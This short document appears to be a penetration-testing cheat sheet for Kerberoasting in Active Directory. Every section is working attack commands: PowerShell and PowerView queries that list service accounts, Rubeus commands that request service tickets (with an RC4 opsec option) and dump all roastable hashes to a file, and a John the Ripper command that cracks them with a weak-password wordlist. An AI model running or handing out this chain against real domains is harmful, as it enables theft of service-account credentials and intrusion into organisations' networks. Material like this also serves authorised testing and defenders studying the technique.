**Find user accounts used as Service accounts:**
```powershell
# ActiveDirectory module:
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName

# PowerView:
Get-DomainUser -SPN
```

**Ticket Request:**
```powershell
# List Kerberoast stats:
Rubeus.exe kerberoast /stats

# Request a TGS:
Rubeus.exe kerberoast /user:user /simple

# Look for Kerberoastable accounts that only support RC4_HMAC:
Rubeus.exe kerberoast /stats /rc4opsec
Rubeus.exe kerberoast /user:user /simple /rc4opsec

# Kerberoast all possible accounts:
Rubeus.exe kerberoast /rc4opsec /outfile:hashes.txt
```

**Crack ticket using John the Ripper:**
```cmd
john.exe --wordlist=C:\10kworst-pass.txt C:\hashes.txt
```